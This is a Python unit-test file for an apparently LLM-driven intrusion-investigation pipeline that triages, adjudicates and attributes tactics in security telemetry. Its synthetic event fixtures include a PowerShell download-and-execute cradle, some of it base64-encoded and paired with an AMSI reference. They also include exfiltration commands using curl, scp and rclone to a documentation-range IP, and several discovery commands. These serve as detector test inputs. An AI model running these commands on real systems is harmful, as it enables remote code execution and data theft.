from __future__ import annotations

import base64
import time
import unittest
from pathlib import Path
from unittest import mock

from submission_agent.config import DEFAULT_ANALYZER, PipelineConfig, RuntimeEnv
from submission_agent.context.assembler import (
    build_investigator_initial_messages,
    build_ta_specialist_messages,
)
from submission_agent.detectors.ta_semantics import build_semantic_ta_pool
from submission_agent.detectors.universal_rules import evaluate_universal_rules
from submission_agent.env.baseline import CrossScenarioBaseline
from submission_agent.env.cluster_builder import _add_login_for_node, _bridge_shared_rare_ext_ips
from submission_agent.env.graph_builder import ScenarioEntityGraph
from submission_agent.env.models import DisjointSet, EntityCluster, ProcessNode
from submission_agent.env.telemetry_store import ScenarioTelemetryStore
from submission_agent.env.templates import build_entity_key
from submission_agent.llm.budget import BudgetTracker
from submission_agent.llm.client import LLMResponse, OpenAICompatClient
from submission_agent.llm.router import ModelRouter, StructuredCallResult, calibrate_max_tokens
from submission_agent.orchestration.ledger import CounterEvidence
from submission_agent.orchestration.nodes.adjudicate import adjudicate_node
from submission_agent.orchestration.nodes.investigate import investigate_node
from submission_agent.orchestration.nodes.ta_attribute import ta_attribute_node
from submission_agent.orchestration.state import (
    InvestigationProposal,
    InvestigationState,
    ScenarioRunContext,
    TriageOutcome,
)
from submission_agent.schema import CandidateHit, NormalizedEvent
from submission_agent.tools.basket import EvidenceBasket
from submission_agent.tools.forensic_tools import ForensicToolbox


def _b64_utf16le(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


def _make_state(
    *,
    graph: ScenarioEntityGraph,
    clusters: list[EntityCluster],
    models: list[str],
    rem_budget: float = 1.5,
    rem_seconds: float = 300.0,
) -> InvestigationState:
    cfg = PipelineConfig.load()
    env = RuntimeEnv(
        answer_path="",
        data_path="",
        openai_base_url="http://localhost:9999/v1",
        openai_api_key="dummy",
        openai_models=models,
    )
    budget = BudgetTracker(max_budget_cny=10.0, total_time_limit_seconds=600.0)
    client = OpenAICompatClient(base_url=env.openai_base_url, api_key="dummy", budget=budget, max_retries=0)
    graph.clusters = clusters
    graph.cluster_by_id = {c.cluster_id: c for c in clusters}
    deadline = time.monotonic() + rem_seconds
    ctx = ScenarioRunContext(
        scenario_name=graph.scenario_name,
        index_path=Path("Label_Index.json"),
        data_dir=Path("data"),
        config=cfg,
        runtime_env=env,
        budget=budget,
        llm_client=client,
        scenario_budget_cny=rem_budget,
        scenario_deadline=deadline,
        prebuilt_graph=graph,
    )
    basket = EvidenceBasket(graph)
    basket.register_visible_clusters([c.cluster_id for c in clusters], is_initial=True)
    state = InvestigationState(
        ctx=ctx,
        scenario_deadline=deadline,
        can_use_llm=True,
        graph=graph,
        basket=basket,
        toolbox=ForensicToolbox(graph, basket),
        router=ModelRouter(client=client, config=cfg, available_models=models),
        initial_clusters=list(clusters),
        rem_budget=rem_budget,
    )
    return state


class TestV16Features(unittest.TestCase):
    def test_disputed_benign_context_passthrough(self) -> None:
        self.assertEqual(DEFAULT_ANALYZER, "aptagent_v24")
        graph = ScenarioEntityGraph("v16-dispute-pass")
        ev = NormalizedEvent(
            physical_id="p1",
            filepath="data/WKS/sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="wks-01",
            timestamp=1704100000.0,
            event_type="Sysmon:3",
            action="3",
            image_path=r"C:\Tools\backup.exe",
            dst_ip="198.51.100.20",
            dst_port="443",
        )
        graph.events["p1"] = ev
        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            start_ts=1704100000.0,
            end_ts=1704100010.0,
            score=3.8,
            event_ids=["p1"],
            core_witness_ids=["p1"],
            max_rule_score=0.86,
        )
        state = _make_state(
            graph=graph,
            clusters=[c1],
            models=["deepseek-v4.1-flash", "glm-5.3", "hy4"],
        )
        state.triage = TriageOutcome(
            status="attack",
            attack_votes=2,
            benign_votes=2,
            total_valid=4,
            consensus_clusters=[c1],
            summary="Triage suspected external backup upload",
            confidence=0.80,
        )
        state.ledger.record_entity_baseline(
            "img=backup.exe",
            "get_entity_baseline(img=backup.exe) | cadence=PERIODIC_BG cross_df=4",
        )
        state.ledger.add_counter_evidence(
            CounterEvidence(target="C001", verdict="benign", reason="scheduled IT backup window")
        )
        state.proposal = InvestigationProposal(
            verdict="benign",
            attack_summary="Verified scheduled IT admin backup via baseline tool",
            confidence=0.91,
            tool_turns=1,
        )

        dummy_resp = LLMResponse(
            content="{}",
            model="glm-5.3",
            reasoning_effort="low",
            prompt_tokens=10,
            completion_tokens=10,
            cost_cny=0.001,
        )
        adj_prompts: list[str] = []

        def _capture_adj(**kwargs: object) -> StructuredCallResult:
            msgs = kwargs.get("messages")
            if isinstance(msgs, list) and len(msgs) >= 2:
                adj_prompts.append(str(msgs[1].get("content", "")))
            return StructuredCallResult(
                ok=True,
                data={"action": "verdict", "verdict": "benign"},
                response=dummy_resp,
                model="deepseek-v4.1-flash",
                cost_cny=0.001,
            )

        with mock.patch.object(state.router, "call_structured", side_effect=_capture_adj):
            adjudicate_node(state)
        self.assertTrue(adj_prompts)
        self.assertIn("Triage suspected external backup upload", adj_prompts[0])
        self.assertIn("Verified scheduled IT admin backup via baseline tool", adj_prompts[0])
        self.assertIn("PERIODIC_BG", adj_prompts[0])

    def test_disputed_benign_overturn_thresholds(self) -> None:
        dummy_resp = LLMResponse(
            content="{}",
            model="deepseek-v4.1-flash",
            reasoning_effort="low",
            prompt_tokens=10,
            completion_tokens=10,
            cost_cny=0.001,
        )

        def _run_case(max_rule: float, votes: list[str], tool_turns: int = 1) -> InvestigationState:
            graph = ScenarioEntityGraph("v16-thresh")
            graph.events["p1"] = NormalizedEvent(
                physical_id="p1",
                filepath="data/H1/ecar.json",
                linenumber=1,
                source_type="ecar",
                host="h1",
                timestamp=1704100000.0,
                event_type="eCAR:PROCESS:CREATE",
                action="CREATE",
                image_path="/usr/bin/tool",
            )
            c1 = EntityCluster(
                cluster_id="C001",
                hosts=["h1"],
                start_ts=1704100000.0,
                end_ts=1704100005.0,
                score=4.5,
                event_ids=["p1"],
                core_witness_ids=["p1"],
                max_rule_score=max_rule,
            )
            st = _make_state(
                graph=graph,
                clusters=[c1],
                models=["deepseek-v4.1-flash", "glm-5.3", "hy4"],
            )
            if max_rule >= 0.90:
                st.strong_signal_clusters = [c1]
            st.triage = TriageOutcome(
                status="attack",
                attack_votes=2,
                benign_votes=2,
                total_valid=4,
                consensus_clusters=[c1],
            )
            st.proposal = InvestigationProposal(
                verdict="benign",
                attack_summary="Routine activity verified by tool",
                confidence=0.88,
                tool_turns=tool_turns,
            )
            panel_models = ["deepseek-v4.1-flash", "glm-5.3", "hy4"]
            outcomes = [
                StructuredCallResult(
                    ok=True,
                    data=(
                        {"verdict": "attack", "confirmed_clusters": ["C001"]}
                        if v == "attack"
                        else {"verdict": "benign"}
                    ),
                    response=dummy_resp,
                    model=panel_models[idx % len(panel_models)],
                    cost_cny=0.001,
                )
                for idx, v in enumerate(votes)
            ]
            with mock.patch.object(st.router, "call_structured", side_effect=outcomes):
                adjudicate_node(st)
            return st

        st_1of3 = _run_case(0.80, ["attack", "benign", "benign", "benign"], tool_turns=1)
        self.assertEqual(st_1of3.mode, "adjudicator_benign")
        self.assertEqual(st_1of3.final_confirmed_ids, [])

        st_2of3 = _run_case(0.80, ["attack", "benign", "attack", "benign"], tool_turns=1)
        self.assertEqual(st_2of3.mode, "adjudicator_benign")
        self.assertEqual(st_2of3.final_confirmed_ids, [])

        st_3of3 = _run_case(0.80, ["attack", "attack", "attack"], tool_turns=1)
        self.assertEqual(st_3of3.final_confirmed_ids, ["p1"])

        st_2of3_strong = _run_case(0.92, ["attack", "benign", "attack", "attack"], tool_turns=1)
        self.assertEqual(st_2of3_strong.final_confirmed_ids, ["p1"])

    def test_is_novel_image_soft_prior_consistency(self) -> None:
        img_h = "rare_tool_hash"

        small = CrossScenarioBaseline(
            num_online_scenarios=3,
            num_prior_scenarios=3,
            prior_image_df={img_h: 1},
        )
        small.modality_online_df["sysmon"] = 3
        small.per_scenario_modalities["s1"] = {"sysmon"}
        small.per_scenario_images["s1"] = {img_h}
        small.per_scenario_image_counts["s1"] = {img_h: 1}
        small.online_image_df[img_h] = 1
        self.assertFalse(small.is_novel_image("s1", img_h, source_family="sysmon"))

        large = CrossScenarioBaseline(
            num_online_scenarios=11,
            num_prior_scenarios=3,
            prior_image_df={img_h: 1},
        )
        large.modality_online_df["sysmon"] = 11
        large.per_scenario_modalities["s1"] = {"sysmon"}
        large.per_scenario_images["s1"] = {img_h}
        large.per_scenario_image_counts["s1"] = {img_h: 1}
        large.online_image_df[img_h] = 1
        self.assertFalse(large.is_novel_image("s1", img_h, source_family="sysmon"))

        unseen_h = "brand_new_tool_hash"
        large.per_scenario_images["s1"].add(unseen_h)
        large.per_scenario_image_counts["s1"][unseen_h] = 1
        large.online_image_df[unseen_h] = 1
        self.assertTrue(large.is_novel_image("s1", unseen_h, source_family="sysmon"))

        large.online_image_df[unseen_h] = 3
        self.assertFalse(large.is_novel_image("s1", unseen_h, source_family="sysmon"))

        large.online_image_df[img_h] = 1
        large.prior_image_df[img_h] = 3
        self.assertFalse(large.is_novel_image("s1", img_h, source_family="sysmon", local_count=2))
        self.assertFalse(large.is_novel_image("s1", img_h, source_family="sysmon", local_count=15))

        large.online_entity_df["ent_common"] = 3
        large.per_scenario_entities["s1"] = {"ent_common": 5}
        self.assertEqual(large.novelty_score("s1", "", entity_hash="ent_common"), 0.0)

    def test_ta_5vote_cross_family_balance_and_budget_downgrade(self) -> None:
        def _capture_ta_models(models: list[str], rem_budget: float) -> list[str]:
            graph = ScenarioEntityGraph("v16-ta-panel")
            graph.events["p1"] = NormalizedEvent(
                physical_id="p1",
                filepath="data/H1/ecar.json",
                linenumber=1,
                source_type="ecar",
                host="h1",
                timestamp=1704100000.0,
                event_type="eCAR:PROCESS:CREATE",
                action="CREATE",
                command_line="whoami",
            )
            c1 = EntityCluster(
                cluster_id="C001",
                hosts=["h1"],
                start_ts=1704100000.0,
                end_ts=1704100001.0,
                score=4.0,
                event_ids=["p1"],
                core_witness_ids=["p1"],
            )
            st = _make_state(graph=graph, clusters=[c1], models=models, rem_budget=rem_budget)
            st.final_confirmed_ids = ["p1"]
            st.proposal = InvestigationProposal(verdict="attack", confirmed_clusters=[c1], attack_summary="test")
            picked: list[str] = []

            def _fake_call(**kwargs: object) -> StructuredCallResult:
                mdl = str(kwargs.get("model") or "")
                picked.append(mdl)
                return StructuredCallResult(
                    ok=True,
                    data={"tactics": [{"ta": "TA0002", "confidence": 0.9, "evidence_aliases": ["E1"]}]},
                    response=LLMResponse(
                        content="{}",
                        model=mdl,
                        reasoning_effort="low",
                        prompt_tokens=10,
                        completion_tokens=10,
                        cost_cny=0.001,
                    ),
                    model=mdl,
                    cost_cny=0.001,
                )

            with mock.patch.object(st.router, "call_structured", side_effect=_fake_call):
                ta_attribute_node(st)
            return picked

        five_models = ["deepseek-v4.1-flash", "glm-5.3", "glm-5.3-flash", "hy4", "hy4-flash"]
        m_full = _capture_ta_models(five_models, rem_budget=0.50)
        self.assertEqual(len(m_full), 5)
        self.assertLessEqual(m_full.count("glm-5.3"), 1)
        self.assertEqual(m_full.count("deepseek-v4.1-flash"), 2)
        self.assertTrue(any(m in {"glm-5.3-flash", "hy4-flash"} for m in m_full))
        self.assertEqual(set(m_full), {"deepseek-v4.1-flash", "glm-5.3", "glm-5.3-flash", "hy4"})

        local_models = ["deepseek-v4.1-flash", "glm-5.3", "glm-5.3-flash"]
        m_local = _capture_ta_models(local_models, rem_budget=0.50)
        self.assertEqual(len(m_local), 5)
        self.assertTrue(set(m_local).issubset(set(local_models)))
        self.assertIn("deepseek-v4.1-flash", m_local)
        self.assertIn("glm-5.3", m_local)
        self.assertIn("glm-5.3-flash", m_local)

        m_tight = _capture_ta_models(five_models, rem_budget=0.10)
        self.assertEqual(len(m_tight), 3)
        self.assertNotIn("glm-5.3", m_tight)
        self.assertNotIn("hy4", m_tight)

    def test_ta_160_event_fingerprint_dedup(self) -> None:
        graph = ScenarioEntityGraph("v16-ta-dedup")
        confirmed: list[str] = []
        for i in range(170):
            pid = f"early-{i}"
            ev = NormalizedEvent(
                physical_id=pid,
                filepath="data/H1/sysmon.xml",
                linenumber=i + 1,
                source_type="sysmon",
                host="wks-01",
                timestamp=1704100000.0 + i * 20.0,
                event_type="Sysmon:7",
                action="7",
                actor_id=f"a-{i}",
                image_path=r"C:\Users\alice\loader.exe",
                target_path=rf"C:\Users\alice\AppData\Local\Temp\plug_{i}.dll",
            )
            graph.events[pid] = ev
            graph.rule_hits_by_id[pid] = [
                CandidateHit(pid, "universal_rules", "EVASION_DLL_SIDELOAD", 0.88, ("TA0005",), "sideload")
            ]
            confirmed.append(pid)

        late_cmds = [
            ("late-d1", "whoami /all"),
            ("late-d2", "nltest /domain_trusts"),
            ("late-d3", "systeminfo"),
            ("late-d4", "ipconfig /all"),
            ("late-d5", "netstat -ano"),
            ("late-d6", "net group \"Domain Admins\" /domain"),
            ("late-d7", "tasklist /svc"),
            ("late-e1", "curl -T /tmp/loot1.tgz http://198.51.100.77/up1"),
            ("late-e2", "scp /tmp/loot2.tgz root@198.51.100.77:/tmp/"),
            ("late-e3", "rclone copy /srv/data remote:bucket"),
        ]
        for idx, (pid, cmd) in enumerate(late_cmds):
            ev = NormalizedEvent(
                physical_id=pid,
                filepath="data/H1/ecar.json",
                linenumber=500 + idx,
                source_type="ecar",
                host="wks-01",
                timestamp=1704110000.0 + idx * 30.0,
                event_type="eCAR:PROCESS:CREATE",
                action="CREATE",
                actor_id=f"late-{idx}",
                image_path=f"/usr/bin/{cmd.split()[0]}",
                command_line=cmd,
            )
            graph.events[pid] = ev
            confirmed.append(pid)

        basket = EvidenceBasket(graph)
        msgs = build_ta_specialist_messages(
            graph=graph,
            basket=basket,
            confirmed_ids=confirmed,
            attack_summary="multi-stage",
            pid_to_clusters={},
            max_events=160,
        )
        body = msgs[1]["content"]
        for _, cmd in late_cmds:
            self.assertIn(cmd, body)

    def test_non_ops_obfuscated_ps_ta0005_secondary(self) -> None:
        enc_mal = _b64_utf16le("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a.ps1')")
        ev_enc = NormalizedEvent(
            physical_id="ps-enc",
            filepath="sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="wks-01",
            event_type="Sysmon:1",
            action="1",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line=f"powershell.exe -enc {enc_mal}",
        )
        hits_enc = evaluate_universal_rules(ev_enc)
        self.assertTrue(
            any(h.rule_id == "EXEC_PS_ENCODED" and h.tactics == ("TA0002",) for h in hits_enc)
        )

        ev_cradle_hid = NormalizedEvent(
            physical_id="ps-crd",
            filepath="sysmon.xml",
            linenumber=2,
            source_type="sysmon",
            host="wks-01",
            event_type="Sysmon:1",
            action="1",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line="powershell.exe -w hidden AmsiUtils; IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/p.ps1')",
        )
        hits_crd = evaluate_universal_rules(ev_cradle_hid)
        self.assertTrue(
            any(h.rule_id == "EXEC_PS_CRADLE" and h.tactics == ("TA0002", "TA0005") for h in hits_crd)
        )

        script_4104 = "[Ref].Assembly.GetType('AmsiUtils'); $b = [Convert]::FromBase64String('AAAA'); IEX ([Text.Encoding]::UTF8.GetString($b))"
        ev_4104_b64 = NormalizedEvent(
            physical_id="ps-4104",
            filepath="winps.xml",
            linenumber=3,
            source_type="win_xml",
            host="wks-01",
            event_type="WinPS:4104",
            action="4104",
            command_line=script_4104,
            extra={"ScriptBlockText": script_4104},
        )
        hits_4104 = evaluate_universal_rules(ev_4104_b64)
        self.assertTrue(
            any(h.rule_id == "EXEC_PS4104_MALICIOUS_SCRIPT" and h.tactics == ("TA0002", "TA0005") for h in hits_4104)
        )

        wrapper_txt = "&chcp.com 65001 > $null\n$exec_wrapper_str = [System.Console]::In.ReadToEnd()\nInvoke-Expression $exec_wrapper_str"
        ev_ops = NormalizedEvent(
            physical_id="ps-ops",
            filepath="sysmon.xml",
            linenumber=4,
            source_type="sysmon",
            host="wks-01",
            event_type="Sysmon:1",
            action="1",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            parent_image=r"C:\Windows\System32\wsmprovhost.exe",
            command_line=f"powershell.exe -EncodedCommand {_b64_utf16le(wrapper_txt)}",
        )
        hits_ops = evaluate_universal_rules(ev_ops)
        self.assertFalse(any("TA0005" in h.tactics for h in hits_ops))
        sem_ops = build_semantic_ta_pool(["ps-ops"], events_by_id={"ps-ops": ev_ops}, rule_hits_by_id={"ps-ops": hits_ops})
        self.assertNotIn("TA0005", sem_ops)

    def test_adjudicate_0of3_rejected_det_anchor_not_reinserted(self) -> None:
        dummy_resp = LLMResponse(
            content="{}",
            model="deepseek-v4.1-flash",
            reasoning_effort="low",
            prompt_tokens=10,
            completion_tokens=10,
            cost_cny=0.001,
        )

        def _run_vote_case(vote_cluster_lists: list[list[str]]) -> InvestigationState:
            graph = ScenarioEntityGraph("v16-det-anchor")
            graph.events["e1"] = NormalizedEvent(
                physical_id="e1",
                filepath="data/H1/ecar.json",
                linenumber=1,
                source_type="ecar",
                host="wks-01",
                timestamp=1704100000.0,
                event_type="eCAR:PROCESS:CREATE",
                action="CREATE",
                image_path="/tmp/implant",
            )
            graph.events["e2"] = NormalizedEvent(
                physical_id="e2",
                filepath="data/H1/ecar.json",
                linenumber=2,
                source_type="ecar",
                host="wks-01",
                timestamp=1704100100.0,
                event_type="eCAR:PROCESS:CREATE",
                action="CREATE",
                image_path=r"C:\Windows\System32\certutil.exe",
            )
            h1 = [CandidateHit("e1", "universal_rules", "EXEC_TEMP_SHM_BINARY", 0.90, ("TA0002",), "implant")]
            h2 = [CandidateHit("e2", "universal_rules", "EXEC_LOLBIN_PROXY", 0.90, ("TA0002", "TA0005"), "lolbin")]
            graph.rule_hits_by_id["e1"] = h1
            graph.rule_hits_by_id["e2"] = h2
            c1 = EntityCluster(
                cluster_id="C001",
                hosts=["wks-01"],
                start_ts=1704100000.0,
                end_ts=1704100010.0,
                score=6.0,
                event_ids=["e1"],
                core_witness_ids=["e1"],
                rule_hits=h1,
                max_rule_score=0.90,
            )
            c2 = EntityCluster(
                cluster_id="C002",
                hosts=["wks-01"],
                start_ts=1704100100.0,
                end_ts=1704100110.0,
                score=5.5,
                event_ids=["e2"],
                core_witness_ids=["e2"],
                rule_hits=h2,
                max_rule_score=0.90,
            )
            st = _make_state(
                graph=graph,
                clusters=[c1, c2],
                models=["deepseek-v4.1-flash", "glm-5.3", "hy4"],
            )
            st.deterministic_clusters = [c1, c2]
            st.proposal = InvestigationProposal(verdict="attack", confirmed_clusters=[c1], confidence=0.9)
            panel_models = ["deepseek-v4.1-flash", "glm-5.3", "hy4"]
            outcomes = [
                StructuredCallResult(
                    ok=True,
                    data={"action": "verdict", "verdict": "attack", "confirmed_clusters": clist},
                    response=dummy_resp,
                    model=panel_models[idx % len(panel_models)],
                    cost_cny=0.001,
                )
                for idx, clist in enumerate(vote_cluster_lists)
            ]
            with mock.patch.object(st.router, "call_structured", side_effect=outcomes):
                adjudicate_node(st)
            return st

        st_0of2_high = _run_vote_case([["C001"], ["C001"]])
        self.assertIn("e1", st_0of2_high.final_confirmed_ids)
        self.assertNotIn("e2", st_0of2_high.final_confirmed_ids)

        st_1of3 = _run_vote_case([["C001", "C002"], ["C001"], ["C001"], ["C001", "C002"]])
        self.assertIn("e1", st_1of3.final_confirmed_ids)
        self.assertIn("e2", st_1of3.final_confirmed_ids)

    def test_investigator_turn0_preexpand_and_complex_final_glm53(self) -> None:
        graph = ScenarioEntityGraph("v16-inv")
        c1_pids: list[str] = []
        for i in range(4):
            pid = f"a-{i}"
            graph.events[pid] = NormalizedEvent(
                physical_id=pid,
                filepath="data/H1/ecar.json",
                linenumber=i + 1,
                source_type="ecar",
                host="wks-01",
                timestamp=1704100000.0 + i,
                event_type="eCAR:PROCESS:CREATE",
                action="CREATE",
                command_line=f"cmd-a-{i}",
            )
            c1_pids.append(pid)
        c2_pids: list[str] = []
        for i in range(25):
            pid = f"b-{i}"
            graph.events[pid] = NormalizedEvent(
                physical_id=pid,
                filepath="data/H2/ecar.json",
                linenumber=i + 1,
                source_type="ecar",
                host="srv-01",
                timestamp=1704100100.0 + i,
                event_type="eCAR:PROCESS:CREATE",
                action="CREATE",
                command_line=f"cmd-b-{i}",
            )
            c2_pids.append(pid)
        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            start_ts=1704100000.0,
            end_ts=1704100004.0,
            score=6.0,
            event_ids=c1_pids,
            core_witness_ids=c1_pids,
            max_rule_score=0.90,
            card_summary="[C001] wks-01",
        )
        c2 = EntityCluster(
            cluster_id="C002",
            hosts=["srv-01"],
            start_ts=1704100100.0,
            end_ts=1704100125.0,
            score=5.5,
            event_ids=c2_pids,
            core_witness_ids=c2_pids,
            max_rule_score=0.85,
            card_summary="[C002] srv-01",
        )
        graph.clusters = [c1, c2]
        graph.cluster_by_id = {"C001": c1, "C002": c2}
        graph.cross_cluster_links = [{"src": "C001", "dst": "C002", "type": "lateral_flow", "indicator": "wks-01->srv-01:445"}]

        basket = EvidenceBasket(graph)
        basket.register_visible_clusters(["C001", "C002"], is_initial=True)
        init_msgs = build_investigator_initial_messages(
            graph=graph,
            basket=basket,
            initial_clusters=[c1, c2],
            is_compact=False,
            pid_to_clusters={},
            preexpand_clusters=[c1, c2],
            max_preexpand_events=14,
        )
        self.assertEqual(len(init_msgs), 2)
        lead_body = init_msgs[1]["content"]
        self.assertIn("<INITIAL_LEAD_EVIDENCE>", lead_body)
        self.assertIn("[GRAPH_LINK] C001<->C002", lead_body)
        self.assertIn("C001", basket.inspected_cluster_ids)
        self.assertNotIn("C002", basket.inspected_cluster_ids)
        self.assertIn("priority sample 10/25 core events", lead_body)
        self.assertIn("offset=0", lead_body)

        local_models = ["deepseek-v4.1-flash", "glm-5.3", "glm-5.3-flash"]
        st_complex = _make_state(graph=graph, clusters=[c1, c2], models=local_models, rem_budget=1.5, rem_seconds=250.0)
        st_complex.is_compact = False
        st_complex.triage = TriageOutcome(
            status="attack",
            attack_votes=4,
            benign_votes=0,
            total_valid=4,
            consensus_clusters=[c1, c2],
        )
        complex_models: list[str] = []
        turn_seq = [
            {"action": "query", "calls": [{"tool": "list_clusters", "args": {"host": "wks-01"}}]},
            {"action": "query", "calls": [{"tool": "list_clusters", "args": {"host": "srv-01"}}]},
            {"action": "query", "calls": [{"tool": "search_indicator", "args": {"indicator": "cmd-a-0"}}]},
            {"action": "query", "calls": [{"tool": "search_indicator", "args": {"indicator": "cmd-b-0"}}]},
            {
                "action": "finalize",
                "verdict": "attack",
                "confirmed_clusters": ["C001", "C002"],
                "attack_chain_summary": "multi-host lateral chain",
                "confidence": 0.92,
            },
        ]

        def _complex_call(**kwargs: object) -> StructuredCallResult:
            idx = len(complex_models)
            mdl = str(kwargs.get("model") or "")
            complex_models.append(mdl)
            payload = turn_seq[min(idx, len(turn_seq) - 1)]
            return StructuredCallResult(
                ok=True,
                data=payload,
                response=LLMResponse(
                    content="{}",
                    model=mdl,
                    reasoning_effort="low",
                    prompt_tokens=10,
                    completion_tokens=10,
                    cost_cny=0.001,
                ),
                model=mdl,
                cost_cny=0.001,
            )

        with mock.patch.object(st_complex.router, "call_structured", side_effect=_complex_call):
            investigate_node(st_complex)
        self.assertTrue(all(m == "deepseek-v4.1-flash" for m in complex_models))

        graph_simple = ScenarioEntityGraph("v16-inv-simple")
        graph_simple.events["a-0"] = graph.events["a-0"]
        cs = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            start_ts=1704100000.0,
            end_ts=1704100001.0,
            score=6.0,
            event_ids=["a-0"],
            core_witness_ids=["a-0"],
            max_rule_score=0.90,
            card_summary="[C001] wks-01",
        )
        st_simple = _make_state(graph=graph_simple, clusters=[cs], models=local_models, rem_budget=1.5, rem_seconds=250.0)
        st_simple.triage = TriageOutcome(
            status="attack",
            attack_votes=4,
            benign_votes=0,
            total_valid=4,
            consensus_clusters=[cs],
        )
        simple_models: list[str] = []
        simple_seq = [
            {"action": "query", "calls": [{"tool": "list_clusters", "args": {"host": "wks-01"}}]},
            {"action": "query", "calls": [{"tool": "search_indicator", "args": {"indicator": "cmd-a-0"}}]},
            {"action": "query", "calls": [{"tool": "search_indicator", "args": {"indicator": "wks-01"}}]},
            {"action": "query", "calls": [{"tool": "trace_lateral_links", "args": {"host": "wks-01"}}]},
            {
                "action": "finalize",
                "verdict": "attack",
                "confirmed_clusters": ["C001"],
                "attack_chain_summary": "single-host",
                "confidence": 0.92,
            },
        ]

        def _simple_call(**kwargs: object) -> StructuredCallResult:
            idx = len(simple_models)
            mdl = str(kwargs.get("model") or "")
            simple_models.append(mdl)
            payload = simple_seq[min(idx, len(simple_seq) - 1)]
            return StructuredCallResult(
                ok=True,
                data=payload,
                response=LLMResponse(
                    content="{}",
                    model=mdl,
                    reasoning_effort="low",
                    prompt_tokens=10,
                    completion_tokens=10,
                    cost_cny=0.001,
                ),
                model=mdl,
                cost_cny=0.001,
            )

        with mock.patch.object(st_simple.router, "call_structured", side_effect=_simple_call):
            investigate_node(st_simple)
        self.assertEqual(simple_models[-1], "deepseek-v4.1-flash")

    def test_deterministic_graph_lineage_store_and_max_tokens(self) -> None:
        self.assertEqual(calibrate_max_tokens("low", 3072), 3072)
        self.assertEqual(calibrate_max_tokens("low", 2048), 3072)
        self.assertEqual(calibrate_max_tokens("low", 4096), 4096)
        self.assertEqual(calibrate_max_tokens("medium", 3072), 6144)

        store = ScenarioTelemetryStore(scenario_name="v16-store")
        ev_pub = NormalizedEvent(
            physical_id="s-pub",
            filepath="data/NET/conn.json",
            linenumber=1,
            source_type="zeek_conn",
            host="sensor",
            timestamp=100.0,
            event_type="zeek:conn",
            src_ip="10.0.0.5",
            dst_ip="172.32.1.5",
            dst_port="443",
        )
        ev_priv = NormalizedEvent(
            physical_id="s-priv",
            filepath="data/NET/conn.json",
            linenumber=2,
            source_type="zeek_conn",
            host="sensor",
            timestamp=101.0,
            event_type="zeek:conn",
            src_ip="10.0.0.5",
            dst_ip="172.20.1.5",
            dst_port="443",
        )
        ev_in_ssh = NormalizedEvent(
            physical_id="s-ssh",
            filepath="data/LNX/syslog.log",
            linenumber=1,
            source_type="syslog",
            host="lnx-01",
            timestamp=102.0,
            event_type="syslog:sshd",
            action="sshd",
            src_ip="198.51.100.42",
        )
        ev_in_4624 = NormalizedEvent(
            physical_id="s-4624",
            filepath="data/WKS/sec.xml",
            linenumber=1,
            source_type="win_security",
            host="wks-01",
            timestamp=103.0,
            event_type="WinSec:4624",
            action="4624",
            src_ip="203.0.113.88",
        )
        ev_in_conn = NormalizedEvent(
            physical_id="s-inconn",
            filepath="data/NET/conn.json",
            linenumber=3,
            source_type="zeek_conn",
            host="sensor",
            timestamp=104.0,
            event_type="zeek:conn",
            src_ip="198.51.100.99",
            dst_ip="10.0.0.8",
            dst_port="22",
        )
        ev_4719 = NormalizedEvent(
            physical_id="s-4719",
            filepath="data/WKS/sec.xml",
            linenumber=2,
            source_type="win_security",
            host="wks-01",
            timestamp=105.0,
            event_type="WinSec:4719",
            action="4719",
        )
        ev_bits = NormalizedEvent(
            physical_id="s-bits",
            filepath="data/WKS/bits.xml",
            linenumber=1,
            source_type="win_xml",
            host="wks-01",
            timestamp=106.0,
            event_type="WinBits:59",
            action="59",
        )
        ev_sudo = NormalizedEvent(
            physical_id="s-sudo",
            filepath="data/LNX/syslog.log",
            linenumber=2,
            source_type="syslog",
            host="lnx-01",
            timestamp=107.0,
            event_type="syslog:sudo",
            action="sudo",
        )
        for ev in (ev_pub, ev_priv, ev_in_ssh, ev_in_4624, ev_in_conn, ev_4719, ev_bits, ev_sudo):
            store.add_event(ev)
        self.assertIn("172.32.1.5", store.ext_entity_counts)
        self.assertNotIn("172.20.1.5", store.ext_entity_counts)
        self.assertIn("in:198.51.100.42", store.ext_entity_counts)
        self.assertIn("in:203.0.113.88", store.ext_entity_counts)
        self.assertIn("in:198.51.100.99", store.ext_entity_counts)
        persist_pids = {store.pids[s] for s in store.persist_slots}
        self.assertTrue({"s-4719", "s-bits", "s-sudo"}.issubset(persist_pids))
        self.assertEqual(build_entity_key(ev_in_ssh), "ent:syslog_src|198.51.100.42")
        self.assertEqual(build_entity_key(ev_in_4624), "ent:auth_src|203.0.113.88")
        self.assertEqual(build_entity_key(ev_in_conn), "ent:src_ip|198.51.100.99")

        graph = ScenarioEntityGraph("v16-bridge")
        f1 = NormalizedEvent(
            physical_id="fl-1",
            filepath="data/H1/sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="wks-01",
            timestamp=1000.0,
            event_type="Sysmon:3",
            action="3",
            dst_ip="198.51.100.66",
            dst_port="443",
        )
        f2 = NormalizedEvent(
            physical_id="fl-2",
            filepath="data/H2/sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="wks-02",
            timestamp=2800.0,
            event_type="Sysmon:3",
            action="3",
            dst_ip="198.51.100.66",
            dst_port="443",
        )
        graph.events["fl-1"] = f1
        graph.events["fl-2"] = f2
        graph.ext_ip_total_hits["198.51.100.66"] = 2
        n1 = ProcessNode(
            key="wks-01:p1",
            host="wks-01",
            image=r"C:\Users\Public\beacon.exe",
            create_ts=1000.0,
            flow_events=[f1],
            rule_hits=[CandidateHit("fl-1", "universal_rules", "C2_SUSPICIOUS_PORT", 0.90, ("TA0011",), "c2")],
        )
        n2 = ProcessNode(
            key="wks-02:p2",
            host="wks-02",
            image=r"C:\Users\Public\beacon.exe",
            create_ts=2800.0,
            flow_events=[f2],
